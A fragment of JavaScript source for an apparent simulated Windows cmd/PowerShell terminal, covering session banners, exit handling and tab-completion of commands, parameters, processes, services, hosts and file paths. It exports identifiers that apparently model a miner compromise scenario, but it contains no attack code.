        if (R.pushMode === 'cmd') env.lines(['Microsoft Windows [Version ' + BUILD + '.' + UBR(env.dev) + ']', '(c) Microsoft Corporation. All rights reserved.', '']);
        else env.lines(['Windows PowerShell', 'Copyright (C) Microsoft Corporation. All rights reserved.', '', 'Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows', '']);
      }
      if (R.popSession) { env.pop(); return; }
      if (R.exited) {
        if (ps.modes.length) { ps.modes.pop(); return; }
        closeSession(env);
      }
    },
    complete(env, parts) {
      psState(env);
      const { state, dev } = env;
      const last = parts[parts.length - 1] || '';
      const first = parts.length <= 1 || /[|;(]$/.test(parts[parts.length - 2] || '');
      if (first && !/[\\/]/.test(last)) {
        const names = Object.values(P.CMD).map((s) => s.name).concat(Object.keys(P.ALIAS), Object.keys(P.NATIVE).filter((n) => !/^(cmd|net|sc)$/.test(n)).concat(['cmd', 'net', 'sc.exe']));
        return names;
      }
      const c0 = lower(parts.filter((p, i) => i === 0 || /[|;]$/.test(parts[i - 1])).pop() || parts[0]);
      const r = P.resolveCmd(c0);
      if (last.startsWith('-') && r && !r.spec.native) return r.spec.params.map((d) => '-' + d.n);
      const extra = [];
      if (/-vm$|-vmnetworkadapter$|-vmharddiskdrive$/.test(r ? lower(r.spec.name) : c0)) extra.push(...vms().ofHost(state, dev.id).map((c) => vms().name(state, c)));
      if (r && /scheduledtask/i.test(r.spec.name)) extra.push(TASK, '-Confirm:$false');
      if (r && /-process$/i.test(r.spec.name)) extra.push(...[...new Set(procs(env).map((p) => p.name))]);
      if (r && /-service$/i.test(r.spec.name)) extra.push(...services(env).map((s) => s.name));
      if (c0 === 'dism') extra.push('/Online', '/Cleanup-Image', '/StartComponentCleanup', '/ResetBase', '/ScanHealth', '/RestoreHealth');
      if (c0 === 'ipconfig') extra.push('/all', '/flushdns', '/displaydns');
      if (['ping', 'tracert', 'test-netconnection', 'tnc', 'test-connection', 'ssh', 'resolve-dnsname', 'nslookup', 'enter-pssession', 'move-vm'].includes(c0)) extra.push(...T.hostWords(state, true));
      try {
        const fs = winFs(env);
        const cut = Math.max(last.lastIndexOf('\\'), last.lastIndexOf('/'));
        const dirPart = cut >= 0 ? last.slice(0, cut + 1) : '';
        const kids = fs.list(fs.abs(env.ctx.cwd, dirPart || '.')) || [];
        const pre = last.slice(cut + 1).toLowerCase();
        for (const k of kids) if (k.name.toLowerCase().startsWith(pre) && !hidden(k)) extra.push(dirPart + (/\s/.test(k.name) ? k.name : k.name) + (isDirNode(fs, k) ? '\\' : ''));
      } catch (e) { /* sem arquivos */ }
      return extra;
    },
  };

  T.win = Object.assign(T.win || {}, { mkR, psState, winFs, procs, services, compromise, minerAlive, taskAlive, host, BUILD, UBR, HOME, TASK, POOL, LOADER, MINER_DIR, instHour, winState, memInfo, envVars, itemObj, resolveNodes, pathsOf, E, sessPid, hotfixes, osName, edition, vmGuid, isDirNode, hidden, tasks, modeOf, procObj: (env, p) => procObj(env, p) });
})();
